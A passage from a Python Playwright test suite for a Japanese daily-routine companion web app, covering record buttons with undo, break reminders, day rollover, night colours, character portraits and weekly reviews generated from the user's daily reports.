        page.click(".act[data-record=wake]")
        self.assertEqual(page.text_content(".act[data-record=wake]"), "✓ 起きた 07:12")
        self.assertIn("done", page.get_attribute(".act[data-record=wake]", "class"))
        self.assertTrue(page.is_visible("#toast"))
        self.assertIn("「起きた」を記録しました", page.text_content("#toast"))
        self.assertIn(page.text_content("#bubble-text"), self.lines_of("morning_wake", "on_time"))
        undo = page.eval_on_selector("#toast .undo", "e => e.getBoundingClientRect().height")
        self.assertGreaterEqual(undo, 44)
        page.click("#toast .undo")
        self.assertEqual(page.text_content(".act[data-record=wake]"), "起きた")
        self.assertFalse(page.is_visible("#toast"))
        self.assertEqual(page.text_content("#bubble-text"), before)
        self.assertEqual(self.primaries(page), ["wake"])
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.records')")), {})

    def test_toast_disappears_after_5_seconds(self):
        page = self.clock_page(7, 12)
        page.click(".act[data-record=wake]")
        page.clock.run_for(5_100)
        self.assertFalse(page.is_visible("#toast"))
        self.assertEqual(page.text_content(".act[data-record=wake]"), "✓ 起きた 07:12")

    def test_tapping_done_button_reopens_undo(self):
        page = self.clock_page(7, 12)
        page.click(".act[data-record=wake]")
        page.clock.run_for(6_000)
        self.assertFalse(page.is_visible("#toast"))
        line = page.text_content("#bubble-text")
        page.click(".act[data-record=wake]")
        self.assertTrue(page.is_visible("#toast"))
        self.assertEqual(page.text_content(".act[data-record=wake]"), "✓ 起きた 07:12")  # 新しい記録はしない
        page.click("#toast .undo")
        self.assertEqual(page.text_content(".act[data-record=wake]"), "起きた")
        self.assertEqual(page.text_content("#bubble-text"), line)  # 出し直したトーストからの取り消しではセリフを変えない

    def test_record_persists_for_today(self):
        page = self.clock_page(7, 12)
        page.click(".act[data-record=wake]")
        page.reload()
        page.wait_for_function("dialogue !== null", timeout=3_000)
        self.assertEqual(page.text_content(".act[data-record=wake]"), "✓ 起きた 07:12")
        self.assertEqual(self.primaries(page), ["breakfast"])  # 起きたは記録済みなので次（朝食）が主（D-046）
        saved = page.evaluate("localStorage.getItem('db.records')")
        self.assertEqual(json.loads(saved)["2026-11-09"]["wake"]["time"], "07:12")
        # 翌日の日付で開くと未記録。前の日の記録は消さずに残し、新しい日の分を足す（D-043）
        page2 = self.clock_page(7, 30, day=10, init_script="if (!localStorage.getItem('db.records')) localStorage.setItem('db.records', %s)" % json.dumps(saved))
        self.assertEqual(page2.text_content(".act[data-record=wake]"), "起きた")
        self.assertEqual(self.primaries(page2), ["wake"])
        page2.click(".act[data-record=wake]")
        both = json.loads(page2.evaluate("localStorage.getItem('db.records')"))
        self.assertEqual({d: v["wake"]["time"] for d, v in both.items()}, {"2026-11-09": "07:12", "2026-11-10": "07:30"})

    def test_done_label_fits_on_small_screen(self):
        page = self.clock_page(9, 3, size=(375, 667), safe=(20, 0))
        page.click(".act[data-record=work_start]")
        self.assertEqual(page.text_content(".act[data-record=work_start]"), "✓ 仕事開始 09:03")
        sw, cw = page.eval_on_selector(".act[data-record=work_start]", "e => [e.scrollWidth, e.clientWidth]")
        self.assertLessEqual(sw, cw)

    def lines_of(self, trigger, cond_id):
        data = json.loads(FIXTURE_DIALOGUE.read_text(encoding="utf-8"))
        return [c for c in data[trigger]["conditions"] if c["id"] == cond_id][0]["lines"]

    # ---------- 休憩の声掛け（D-194）：前回使ってから3時間たって開いたら、ホームで休憩を促す ----------
    def seen_init(self, day, h, m):
        return "localStorage.setItem('db.lastSeen', JSON.stringify({ at: %d }));" % self.at_ms(day, h, m)

    def test_break_line_after_three_hours_away(self):
        """仕事の時間に、前回使ってから3時間以上（昼食をはさんだら昼食の後から）たって開くと、ホームで1回だけ休憩を促す（通知はしない）"""
        lines = self.lines_of("break_gap", "default")
        page = self.clock_page(16, 0, init_script=self.seen_init(9, 12, 40))  # 12:40 から 3時間20分
        self.assertIn(self.bubble(page), lines)
        b = json.loads(page.evaluate("localStorage.getItem('db.scenes')"))["shown"]["break_gap"]
        self.assertEqual(b, str(self.at_ms(9, 12, 40)))
        self.assertGreaterEqual(json.loads(page.evaluate("localStorage.getItem('db.lastSeen')"))["at"], self.at_ms(9, 16, 0))  # 開いたら今の時刻に
        page.evaluate("applyOpenParams(new URLSearchParams())")  # 開き直しても、同じ空き時間には2回言わない
        self.assertNotIn(self.bubble(page), lines)
        # 昼食をはさんだ：昼食の後（12:30）から数えるので、まだ1時間
        page = self.clock_page(13, 30, init_script=self.seen_init(9, 10, 0))
        self.assertNotIn(self.bubble(page), lines)
        # 昼食の時間の中に開いた
        page = self.clock_page(12, 10, init_script=self.seen_init(9, 8, 0))
        self.assertNotIn(self.bubble(page), lines)
        # 仕事の前に使っていた：仕事開始（9:00）から数える。11:30 はまだ2時間30分
        page = self.clock_page(11, 30, init_script=self.seen_init(9, 7, 0))
        self.assertNotIn(self.bubble(page), lines)
        # 前の日から開いていない：今日の仕事開始・昼食の後から数える（日付をまたいでも）
        page = self.clock_page(15, 40, init_script=self.seen_init(8, 22, 0))
        self.assertIn(self.bubble(page), lines)
        # 仕事の時間の外（仕事終わり 18:30 のあと）・仕事終わりを押した・休日は言わない
        page = self.clock_page(19, 0, init_script=self.seen_init(9, 13, 0))
        self.assertNotIn(self.bubble(page), lines)
        done = "localStorage.setItem('db.records', JSON.stringify({ '2026-11-09': { work_end: { time: '15:50', at: %d } } }));" % self.at_ms(9, 15, 50)
        page = self.clock_page(16, 0, init_script=self.seen_init(9, 12, 40) + done)
        self.assertNotIn(self.bubble(page), lines)
        page = self.clock_page(16, 0, day=14, init_script=self.seen_init(14, 12, 40))  # 土曜
        self.assertNotIn(self.bubble(page), lines)
        # 初めて開いた（前回の時刻がない）
        page = self.clock_page(16, 0)
        self.assertNotIn(self.bubble(page), lines)

    def test_break_line_on_resume_without_notifications(self):
        """裏から戻ったときも判定する。通知の許可がなくても出る。休憩の通知は予約しない（D-194）"""
        lines = self.lines_of("break_gap", "default")
        page = self.clock_page(13, 0, init_script="Object.defineProperty(Notification, 'permission', { get: () => 'denied' });")
        self.assertNotIn(self.bubble(page), lines)
        self.hide_and_return(page, (3 * 60 + 5) * 60 * 1000)  # 16:05 に戻る（13:00 から3時間5分）
        page.wait_for_function("(l) => l.includes(document.getElementById('bubble-text').textContent)", arg=lines, timeout=3_000)
        self.hide_and_return(page, 15 * 60 * 1000)  # 15分だけ離れて戻った：言わない
        self.assertNotIn(self.bubble(page), lines)
        self.assertEqual(page.evaluate("Object.keys(Voice.plan()).filter((k) => k.startsWith('break:'))"), [])

    # ---------- 開いたときの判定し直し（T10） ----------
    def hide_and_return(self, page, ms):
        page.evaluate("window.__vis = 'hidden'; document.dispatchEvent(new Event('visibilitychange'))")
        page.clock.fast_forward(ms)
        page.evaluate("window.__vis = 'visible'; document.dispatchEvent(new Event('visibilitychange'))")

    def test_resume_after_long_hide_refreshes_home(self):
        page = self.clock_page(7, 12, "&source=webpush&trigger=midday_check.meal_overdue&line=0")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        self.hide_and_return(page, 15 * 3600 * 1000)  # 15時間後（22:12）に戻る
        self.assertEqual(page.get_attribute("body", "data-period"), "night")
        self.assertFalse(page.evaluate("document.body.classList.contains('from-notification')"))
        self.assertIn(page.text_content("#bubble-text"), self.idle_lines("night"))
        self.assertEqual(page.text_content("#clock-time"), "22:12")

    def test_short_hide_keeps_line(self):
        page = self.clock_page(7, 12, "&source=webpush&trigger=midday_check.meal_overdue&line=0")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        line = page.text_content("#bubble-text")
        self.hide_and_return(page, 5 * 60 * 1000)
        self.assertEqual(page.text_content("#bubble-text"), line)
        self.assertTrue(page.evaluate("document.body.classList.contains('from-notification')"))

    def test_sw_message_fallback_applies_trigger(self):
        page = self.clock_page(12, 41)
        page.wait_for_function("document.getElementById('bubble-text').textContent !== '…'", timeout=3_000)
        page.evaluate("""navigator.serviceWorker.dispatchEvent(new MessageEvent('message', { data: {
          type: 'open-url', url: location.origin + '/index.html?source=webpush&trigger=midday_check.meal_overdue&line=0' } }))""")
        page.wait_for_function("document.body.classList.contains('from-notification')", timeout=3_000)
        self.assertEqual(page.text_content("#bubble-text"), "そろそろ飯の時間、過ぎてるぞ。食べたら開いて押しておけ。")
        self.assertEqual(self.primaries(page), ["work_start"])

    def test_records_reload_when_date_changes(self):
        # 1日の区切りは朝4時（D-034）。0時をまたいでも今日の記録のまま、4時をまたぐと新しい日になる
        page = self.clock_page(23, 58)
        page.click(".act[data-record=sleep]")
        self.assertIn("done", page.get_attribute(".act[data-record=sleep]", "class"))
        page.clock.run_for(3 * 60 * 1000)  # 0:01 になる
        self.assertIn("done", page.get_attribute(".act[data-record=sleep]", "class"))
        page.clock.fast_forward(4 * 3600 * 1000)  # 4:01 になる
        page.clock.run_for(1500)
        self.assertEqual(page.evaluate("Object.keys(Records.day())"), [])
        self.assertEqual(page.eval_on_selector_all(".act", "els => els.map(e => e.dataset.record)"), ["wake"])

    def test_records_before_4am_belong_to_previous_day(self):
        # フェーズ1の保存の形（records.today）から開く＝引き継ぎも兼ねて確かめる
        saved = json.dumps({"date": "2026-11-09", "items": {"wake": "07:12"}})
        page = self.clock_page(1, 30, day=10, init_script="localStorage.setItem('records.today', %s)" % json.dumps(saved))
        self.assertEqual(page.evaluate("Records.day().wake.time"), "07:12")
        page = self.clock_page(4, 0, day=10, init_script="localStorage.setItem('records.today', %s)" % json.dumps(saved))
        self.assertEqual(page.text_content(".act[data-record=wake]"), "起きた")

    # ---------- 夜の配色（T11, D-019 Q5=暗くする） ----------
    def test_night_palette(self):
        page = self.clock_page(23, 48)
        self.assertEqual(page.get_attribute("body", "data-period"), "night")
        self.assertEqual(page.evaluate("getComputedStyle(document.body).backgroundColor"), "rgb(16, 38, 31)")  # D-021
        page = self.clock_page(13, 0)
        self.assertEqual(page.evaluate("getComputedStyle(document.body).backgroundColor"), "rgb(24, 58, 47)")  # D-021
        page = self.clock_page(4, 30, day=10)  # 4時台はセリフだけ朝。配色は5時まで暗いまま（D-198）
        self.assertEqual(page.evaluate("periodOf()"), "morning")
        self.assertEqual(page.evaluate("getComputedStyle(document.body).backgroundColor"), "rgb(16, 38, 31)")
        page = self.clock_page(1, 30, day=10)  # 深夜も夜と同じ配色（D-195）
        self.assertEqual(page.get_attribute("body", "data-period"), "latenight")
        self.assertEqual(page.evaluate("getComputedStyle(document.body).backgroundColor"), "rgb(16, 38, 31)")

    # ---------- 見た目の決まり v7（D-021, D-022） ----------
    def test_line_enter_animation_runs_and_stops_with_reduced_motion(self):
        page = self.clock_page(7, 12)
        page.wait_for_function("document.getElementById('bubble-text').classList.contains('line-enter')", timeout=3_000)
        self.assertEqual(page.eval_on_selector("#bubble-text", "e => getComputedStyle(e).animationName"), "hook-in")
        page.emulate_media(reduced_motion="reduce")
        self.assertEqual(page.eval_on_selector("#bubble-text", "e => getComputedStyle(e).animationName"), "none")

    def test_focus_shows_gold_edge_on_cut_buttons(self):
        page = self.clock_page(13, 30)  # 休憩は主ボタンにならない（D-046）
        page.keyboard.press("Tab")
        page.focus(".act[data-record=break]")
        page.keyboard.press("Shift+Tab")
        page.keyboard.press("Tab")
        bg = page.eval_on_selector(".act[data-record=break]",
                                   "e => e.matches(':focus-visible') ? getComputedStyle(e).backgroundColor : 'not-focus-visible'")
        self.assertEqual(bg, "rgb(232, 196, 92)")

    # 最初から入っている立ち絵（D-222）。色の付いた四角を絵の代わりにして、portrait-default.js と画像を差し替える
    START_COLORS = {"base": (40, 120, 90, 255), "work": (50, 50, 200, 255), "trouble": (200, 200, 50, 255)}

    def start_routes(self, missing=(), **conf):
        item = lambda k: {"src": f"img/portrait/{k}-1.png", "w": 300, "h": 600, "alpha": False}
        data = {"base": item("base"), "faces": {k: item(k) for k in self.START_COLORS if k != "base"}, "scale": 1.2, "x": 5, "y": -3, "ui": 20, "spots": {"head": [{"x": 0.5, "y": 0.1, "r": 0.1}]}, **conf}
        def image(route):
            k = route.request.url.split("/")[-1].split("-")[0]
            if k in missing:
                route.fulfill(status=404, body="")
            else:
                route.fulfill(status=200, content_type="image/png", body=make_png(30, 60, self.START_COLORS[k]))
        js = "const PORTRAIT_DEFAULT = %s;" % json.dumps(data)
        return {**self.REAL_LINES, "**/portrait-default.js": lambda r: r.fulfill(status=200, content_type="text/javascript", body=js), "**/img/portrait/*": image}

    def start_page(self, routes=None, extra=None, hour=11):
        init = "".join("if (!localStorage.getItem('%s')) localStorage.setItem('%s', %s);" % (k, k, json.dumps(json.dumps(v, ensure_ascii=False))) for k, v in (extra or {}).items())
        page = self.clock_page(hour, 0, "#home", day=10, init_script=init, routes=routes or self.start_routes())
        page.wait_for_function("document.getElementById('bubble-text').textContent !== ''", timeout=3_000)
        return page

    def shown_color(self, page, color):
        # 色を読む途中で次の画像に替わると読めないことがあるので、そのときは読み直す
        page.wait_for_function("(want) => document.getElementById('portrait-photo').naturalWidth > 0 && (%s)().then((c) => String(c) === want, () => false)" % self.PIXEL,
                               arg=",".join(map(str, color[:3])), timeout=5_000)

    def test_start_portrait_shows_from_the_beginning(self):
        """何もしなくても、最初から立ち絵と表情が出る。位置・大きさ・透け具合・触る場所も決めてある（D-222）"""
        page = self.start_page()
        page.evaluate("showLine('touch.hand')")
        self.shown_color(page, self.START_COLORS["work"])  # おまかせ：仕事の時間帯
        self.assertEqual([page.get_attribute("#portrait", "role"), page.get_attribute("#portrait", "aria-label")], ["img", "キィニチの立ち絵"])
        style = page.get_attribute("#portrait-photo", "style")
        self.assertIn("left: 55%; top: 47%; transform: translate(-50%, -50%) scale(1.2)", style)
        self.assertEqual(page.evaluate("getComputedStyle(document.body).getPropertyValue('--ui-clear')"), "0.2")
        self.assertEqual(page.evaluate("Portrait.spots()"), {"head": [{"x": 0.5, "y": 0.1, "r": 0.1}]})
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, self.START_COLORS["trouble"])
        page.evaluate("showLine('home.tasks_all')")  # 柔らかいの絵がなければ、通常の絵
        self.shown_color(page, self.START_COLORS["base"])
        # 設定：自分の写真に替えられることを書く。初期設定に戻すは、変えたあとだけ。表情ごとの画像を選ぶ所はない（D-236）
        page.evaluate("location.hash = '#set-kiinichi'")
        self.assertIn("最初から入っている立ち絵", page.text_content("#portrait-state"))
        self.assertEqual([page.is_visible("#portrait-adjust"), page.is_visible("#portrait-reset"), "表情" in page.text_content("#view-set-kiinichi")], [True, False, False])
        self.assertIsNone(page.evaluate("localStorage.getItem('db.portrait')"))

    def test_start_portrait_can_be_adjusted_and_reset(self):
        """最初の立ち絵も、位置と大きさを合わせられる。「最初の位置」「初期設定に戻す」で、決めてある置き方に戻る（D-222）"""
        page = self.start_page()
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-adjust")
        page.wait_for_selector("#portrait-editor", state="visible")
        self.assertEqual([page.input_value("#portrait-scale"), page.input_value("#portrait-clear")], ["120", "20"])
        page.fill("#portrait-scale", "200")
        page.click("#portrait-center")
        self.assertEqual(page.input_value("#portrait-scale"), "120")
        page.fill("#portrait-scale", "150")
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        saved = page.evaluate("JSON.parse(localStorage.getItem('db.portrait'))")
        self.assertEqual([saved["builtin"], saved["scale"], saved["x"], saved["spots"]], ["img/portrait/base-1.png", 1.5, 5, {"head": [{"x": 0.5, "y": 0.1, "r": 0.1}]}])
        page.reload()
        page.wait_for_function("document.body.classList.contains('has-photo')", timeout=5_000)
        self.assertIn("scale(1.5)", page.get_attribute("#portrait-photo", "style"))
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, self.START_COLORS["trouble"])  # 合わせたあとも、表情はそのまま替わる
        # 絵が差し替わったら、前の絵に合わせた置き方は使わない
        self.assertEqual(page.evaluate("(() => { const c = JSON.parse(localStorage.getItem('db.portrait')); localStorage.setItem('db.portrait', JSON.stringify({ ...c, builtin: 'img/portrait/base-0.png' })); const s = Portrait.conf().scale; localStorage.setItem('db.portrait', JSON.stringify(c)); return [s, Portrait.conf().scale]; })()"), [1.2, 1.5])
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-reset")
        self.assertNotIn("外して", page.text_content("dialog[open]"))
        page.click("dialog[open] button:text-is('初期設定に戻す')")
        page.wait_for_function("localStorage.getItem('db.portrait') === null", timeout=3_000)
        self.assertTrue(page.is_hidden("#portrait-reset"))
        page.wait_for_function("document.getElementById('portrait-photo').style.transform.includes('scale(1.2)')", timeout=3_000)

    def test_own_photo_wins_over_the_start_portrait(self):
        """写真を選んだ人は、いつもその1枚だけ（最初の絵の表情は混ざらない。表情ごとの画像を足す所もない）。外せば最初の立ち絵に戻る（D-222・D-236）"""
        page = self.start_page()
        page.evaluate("location.hash = '#set-kiinichi'")
        self.choose_photo(page, make_png(300, 600, (200, 50, 50, 255)))
        page.click("#portrait-save")
        page.wait_for_selector("#portrait-editor", state="hidden")
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, (200, 50, 50))
        self.assertIsNone(page.evaluate("Face.update(new Date())"))
        page.evaluate("location.hash = '#set-kiinichi'")
        self.assertIn("写真から選んだ画像", page.text_content("#portrait-state"))
        self.assertEqual([page.is_visible("#portrait-adjust"), page.is_visible("#portrait-reset"), "表情" in page.text_content("#view-set-kiinichi")], [True, True, False])
        page.evaluate("location.hash = '#set-kiinichi'")
        page.click("#portrait-reset")
        page.click("dialog[open] button:text-is('初期設定に戻す')")
        page.wait_for_function("localStorage.getItem('db.portrait') === null", timeout=3_000)
        page.evaluate("location.hash = '#home'")
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, self.START_COLORS["trouble"])

    def test_start_portrait_when_images_cannot_be_read(self):
        """写真が読めないときは最初の立ち絵。最初の立ち絵も読めなければ紋章。表情だけ読めなければ通常の絵（D-222）"""
        page = self.start_page(extra={"db.portrait": self.FACE_BASE})  # 置き方はあるのに、画像がない
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, self.START_COLORS["trouble"])
        self.assertIn("もう一度「写真から選ぶ」", page.text_content("#portrait-status"))
        self.assertEqual(page.evaluate("JSON.parse(localStorage.getItem('db.portrait')).w"), 300)  # 自分の置き方は消さない
        page = self.start_page(routes=self.start_routes(missing=("trouble",)))
        page.evaluate("showLine('touch.rapid')")
        self.shown_color(page, self.START_COLORS["base"])
        page = self.start_page(routes=self.start_routes(missing=("base", "work", "trouble")))
        page.wait_for_timeout(500)
        self.assertEqual([page.get_attribute("#portrait", "data-art"), page.is_hidden("#portrait-layer")], ["none", True])

    def test_emblem_shows_without_portrait(self):
        page = self.clock_page(7, 12)
        page.wait_for_timeout(300)
        self.assertEqual(page.get_attribute("#portrait", "data-art"), "none")
        self.assertEqual(page.get_attribute("#portrait", "aria-hidden"), "true")
        self.assertIn("canopy-emblem", page.eval_on_selector("#portrait", "e => getComputedStyle(e).backgroundImage"))

    def test_fret_band_does_not_overlap_record_buttons(self):
        for size, safe in DEVICES:
            with self.subTest(size=size):
                page = self.clock_page(9, 3, size=size, safe=safe)
                gap = page.evaluate("""() => {
                  const act = document.querySelector('.act').getBoundingClientRect();
                  const tb = document.querySelector('.tabbar');
                  const h = parseFloat(getComputedStyle(tb, '::before').height);
                  return tb.getBoundingClientRect().top - h - act.bottom;
                }""")
                self.assertGreaterEqual(gap, 0)

    def test_toast_edge_drawn_with_before(self):
        page = self.clock_page(7, 12)
        page.click(".act[data-record=wake]")
        r = page.evaluate("""() => { const t = document.getElementById('toast'); const cs = getComputedStyle(t);
          return { border: cs.borderTopStyle, clip: cs.clipPath !== 'none', before: getComputedStyle(t, '::before').content }; }""")
        self.assertEqual(r["border"], "none")
        self.assertTrue(r["clip"])
        self.assertEqual(r["before"], '""')

    def test_no_voice_button(self):
        # 声の再生は見送り（D-023）。ボタンも音のファイルもない
        page = self.clock_page(12, 41, "&source=webpush&trigger=midday_check.meal_overdue&line=0")
        self.assertIsNone(page.query_selector("#play-voice"))
        self.assertIsNone(page.query_selector("#audio-status"))
        sw = (APP_DIR / "sw.js").read_text(encoding="utf-8")
        self.assertNotIn("audio", sw)
        self.assertFalse((APP_DIR / "audio").exists())

    # ---------- R5（2026-11-18）：スイッチ・記録の一覧・先週のひとこと・控えの失敗 ----------
    def test_switch_shows_state_with_track_and_knob(self):
        """スイッチは溝とつまみで状態を見せ、オンはライム（CR-F07）。文字（オン／オフ）とaria-checkedはそのまま。"""
        page = self.clock_page(21, 0, "#set-kiinichi")
        page.evaluate("() => { const s = document.styleSheets[0]; s.insertRule('*, *::before, *::after { transition: none !important; }', s.cssRules.length); }")  # 動きの途中の色を読まない
        track = lambda: page.evaluate("getComputedStyle(document.getElementById('pref-lines'), '::before').backgroundColor")
        self.assertEqual(track(), "rgb(185, 227, 95)")
        page.click("#pref-lines")
        self.assertEqual(page.get_attribute("#pref-lines", "aria-checked"), "false")
        self.assertNotEqual(track(), "rgb(185, 227, 95)")
        size = page.eval_on_selector("#pref-lines", "e => [e.getBoundingClientRect().width, e.getBoundingClientRect().height]")
        self.assertTrue(size[0] >= 44 and size[1] >= 44, size)

    def test_holiday_days_in_one_row(self):
        """休日の曜日 7 つは折り返さず 1 本の帯に並び、どれも 44px 以上（CR-F09）。"""
        page = self.clock_page(21, 0, "#schedule", size=(375, 667))
        page.click("#routine-open")  # 毎日の時刻は予定の画面に移した（D-060 ⑭）
        boxes = page.eval_on_selector_all("#routine-holidays .cut-btn", "els => els.map(e => { const r = e.getBoundingClientRect(); return [Math.round(r.top), r.width, r.height]; })")
        self.assertEqual(len({b[0] for b in boxes}), 1, boxes)
        self.assertTrue(all(w >= 44 and h >= 44 for _, w, h in boxes), boxes)

    def test_records_sheet_skip_is_quiet(self):
        """記録の一覧の「今日はなし」は文字だけの控えめな操作、「記録」が行の主な操作（CR-F08）。"""
        page = self.clock_page(8, 0)
        page.click("#records-more")
        row = "#records-list li[data-record=breakfast]"
        self.assertIn("skip", page.get_attribute(row + " button:text-is('今日はなし')", "class"))
        self.assertIn("rec", page.get_attribute(row + " button:text-is('記録')", "class"))

    def test_first_meal_and_bath_length_is_one_hour(self):
        """D-232：初めて使う端末の食事・入浴は1時間。使っている端末の長さ（保存した値・長さを持たない古いデータ）は変えない"""
        page = self.clock_page(10, 0)
        mins = lambda expr: page.evaluate("(() => { const w = %s; return ['breakfast', 'lunch', 'dinner', 'bath'].map((k) => w[k].min); })()" % expr)
        for expr in ("Routine.defaults().weekday", "Routine.defaults('08:00', '00:00', 'none', { bath: '22:00' }).holiday"):
            self.assertEqual(mins(expr), [60] * 4)
        self.assertEqual(mins("Routine.oldDefaults().weekday"), [30] * 4)
        page.evaluate("Store.write(DB.routine, { weekday: { wake: '06:30', breakfast: '07:00', lunch: '12:00', dinner: '19:00', bath: '21:00', sleep: '23:00' }, holiday: {} })")
        self.assertEqual(mins("Routine.load().weekday"), [30] * 4)
        page.evaluate("(() => { const r = Routine.defaults(); r.weekday.lunch.min = 45; Routine.save(r); })()")
        self.assertEqual(page.evaluate("Routine.load().weekday.lunch.min"), 45)

    def test_lines_use_full_width_and_keep_last_words_together(self):
        """D-231：セリフは面の端まで使って折り返し（text-wrap: pretty は iOS 26 で端よりずっと手前に切れる）、最後の行に1〜2文字だけを残さない"""
        css = re.sub(r"/\*.*?\*/", "", (APP_DIR / "style.css").read_text(encoding="utf-8"), flags=re.S)
        self.assertNotRegex(css, r"text-wrap:\s*(pretty|balance)")
        page = self.clock_page(10, 0)
        got = page.evaluate("""(real) => {
          const el = document.getElementById('bubble-text'), out = { multi: 0, short: [], early: [] }, all = new Set();
          const walk = (x, k) => { if (Array.isArray(x)) x.forEach((v) => walk(v, k)); else if (typeof x === 'string') { if (/lines/.test(k)) all.add(kinichOnly(x)); } else if (x && typeof x === 'object') for (const [a, b] of Object.entries(x)) walk(b, a); };
          walk(real, '');
          const g = document.createRange();
          // 日本語の字体がない所（GitHub の検査機）は文字の幅が違うので、1行に入る文字の数が実機と同じになるよう、面の幅を文字の幅に合わせる
          el.textContent = 'あ'.repeat(10);
          g.selectNodeContents(el);
          const em = g.getBoundingClientRect().width / 10;
          el.style.width = `${el.getBoundingClientRect().width * em / parseFloat(getComputedStyle(el).fontSize)}px`;
          const right = el.getBoundingClientRect().right;
          for (const t of all) {
            if (!t || t.includes('{')) continue;
            putLine(el, t);
            if (el.textContent !== t) out.short.push('文が変わった：' + t);
            const lines = [];
            for (const n of [...el.childNodes].map((x) => (x.nodeType === 3 ? x : x.firstChild)).filter(Boolean)) for (let i = 0; i < n.length; i++) {
              g.setStart(n, i); g.setEnd(n, i + 1);
              const r = g.getClientRects()[0];
              if (!r) continue;
              const last = lines[lines.length - 1];
              if (!last || r.top > last.top + 4) lines.push({ top: r.top, n: 1, right: r.right }); else { last.n++; last.right = r.right; }
            }
            if (lines.length < 2) continue;
            out.multi++;
            if (lines[lines.length - 1].n <= 2) out.short.push(t);
            if (lines.slice(0, -1).some((l) => right - l.right > 6 * em)) out.early.push(t); // 「。……楽しみ」のように切れない並びと、離さない最後の3文字の分は空く
          }
          return out;
        }""", json.loads((APP_DIR / "data" / "dialogue.json").read_text(encoding="utf-8")))  # 本物のセリフ集で測る
        self.assertGreater(got["multi"], 300)
        self.assertEqual([got["short"], got["early"]], [[], []])

    def test_weekly_in_summary_and_entry_on_report(self):
        """週報は週次サマリーのふりかえりの中（D-114・D-148）。何から作ったかを添える（CR-G05）。日報の画面は入口だけ"""
        page, calls = self.weekly_page(self.WEEK_REPORTS, view="report")  # 日報の画面を開いても作る
        page.wait_for_selector("#weekly-entry", state="visible", timeout=5_000)
        self.assertEqual(len(calls), 1)
        self.assertEqual(page.text_content("#weekly-entry"), "先週のふりかえり ›")  # 短く小さく（D-115）
        box = page.eval_on_selector("#weekly-entry", "e => { const r = e.getBoundingClientRect(); return [r.width, r.height]; }")
        self.assertLess(box[0], 200)
        self.assertGreaterEqual(box[1], 44)
        self.assertTrue(page.is_hidden("#weekly"))  # 日報の画面には出さない
        page.click("#weekly-entry")
        page.wait_for_selector("#view-summary", state="visible")
        self.assertTrue(page.is_visible("#weekly"))
        self.assertTrue(page.evaluate("!!document.querySelector('#view-summary #weekly')"))
        self.assertEqual(page.text_content("#summary-review-title"), "先週のふりかえり11/9(月)〜11/15(日)")
        self.assertIn("日報 3 日分", page.text_content("#weekly-basis"))
        self.assertNotIn("Claude", page.text_content("#weekly-basis"))  # AI の名前は出さない（D-169）
        self.assertTrue(page.text_content("#weekly-basis").endswith("と記録から書いています"))
        self.assertEqual(len(calls), 1)

    def test_weekly_this_week_after_sunday_report(self):
        """W-1（D-148・D-244）：日曜の日報を保存したら「今週のふりかえり」の入口を出し、開いたときにその週の週報を作る。それまでは先週の分。月曜になっても作り直さない"""
        reports = {"2026-11-09": {"mood": "good", "done": "a", "savedAt": 1}, "2026-11-11": {"mood": "normal", "done": "b", "savedAt": 2},
                   "2026-11-13": {"mood": "tired", "done": "c", "savedAt": 3}}
        page, calls = self.weekly_page(reports, day=15, hour=21)  # 日曜の夜でも、日曜の日報がまだなら先週（11/2〜。日報なし）
        page.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls, [])
        self.assertEqual(page.text_content("#summary-review-title"), "先週のふりかえり11/2(月)〜11/8(日)")
        self.assertEqual(page.text_content("#weekly-line"), "今週は記録が少ない。振り返りは、書いた週にまとめてやる。")  # 書いた日が0日：決まった一言
        self.assertTrue(page.is_hidden("#weekly-basis"))
        self.assertTrue(page.is_hidden("#weekly-reply"))
        page.evaluate("location.hash = '#report'")
        page.fill("#report-log", "日曜は部屋を片付けた")
        page.click("#report-save")  # 日曜の日報を保存した → 入口だけ出す。まだ作らない
        page.wait_for_function("document.getElementById('weekly-entry').textContent.includes('今週のふりかえり')", timeout=5_000)
        self.assertTrue(page.is_visible("#weekly-entry"))
        page.evaluate("Weekly.render(); Report.render()")
        page.wait_for_timeout(200)
        self.assertEqual(calls, [])
        page.click("#weekly-entry")
        page.wait_for_function("document.getElementById('weekly-line').textContent.startsWith('月曜の資料作り')", timeout=5_000)
        self.assertEqual(len(calls), 1)
        self.assertIn('<log label="できごと">日曜は部屋を片付けた</log>', calls[0]["input"])
        self.assertEqual(calls[0]["week"], "2026-11-09")
        self.assertIn('<unfinished>日（日報まで。夜の記録はまだ）</unfinished>', calls[0]["input"])
        self.assertIn('<week start="2026-11-09" end="2026-11-15" label="今週" />', calls[0]["input"])
        page.evaluate("location.hash = '#summary'")
        self.assertEqual(page.text_content("#summary-review-title"), "今週のふりかえり11/9(月)〜11/15(日)")
        self.assertIn("今週の日報 4 日分", page.text_content("#weekly-basis"))
        # 次の日（月曜）は同じ週を「先週」として出し、作り直さない
        weekly = page.evaluate("localStorage.getItem('db.weekly')")
        reports2 = page.evaluate("localStorage.getItem('db.reports')")
        page2, calls2 = self.weekly_page({}, day=16, hour=9, extra_init="localStorage.setItem('db.weekly', %s); localStorage.setItem('db.reports', %s);" % (json.dumps(weekly), json.dumps(reports2)))
        page2.wait_for_selector("#weekly", state="visible", timeout=5_000)
        self.assertEqual(calls2, [])
        self.assertIn("先週のふりかえり", page2.text_content("#summary-review-title"))

    PAST_WEEKS = {"2026-10-20": {"mood": "good", "log": "引っ越しの見積もり", "savedAt": 1}, "2026-11-03": {"mood": "tired", "log": "消えたい", "tasks": ["請求書", "掃除"], "savedAt": 2}}

    def test_review_can_go_back_to_past_weeks(self):
        """D-234：‹ › で過ぎた週のふりかえりを見られる。調子・週報・返事・数はその週のもの。新しい週報は作らず、返事・書き直し・見直しの提案は出さない。
        日報も週報もない週はそう書く。いちばん古い週で止まる。来週の予定は変えない。開き直したら新しい週に戻る"""
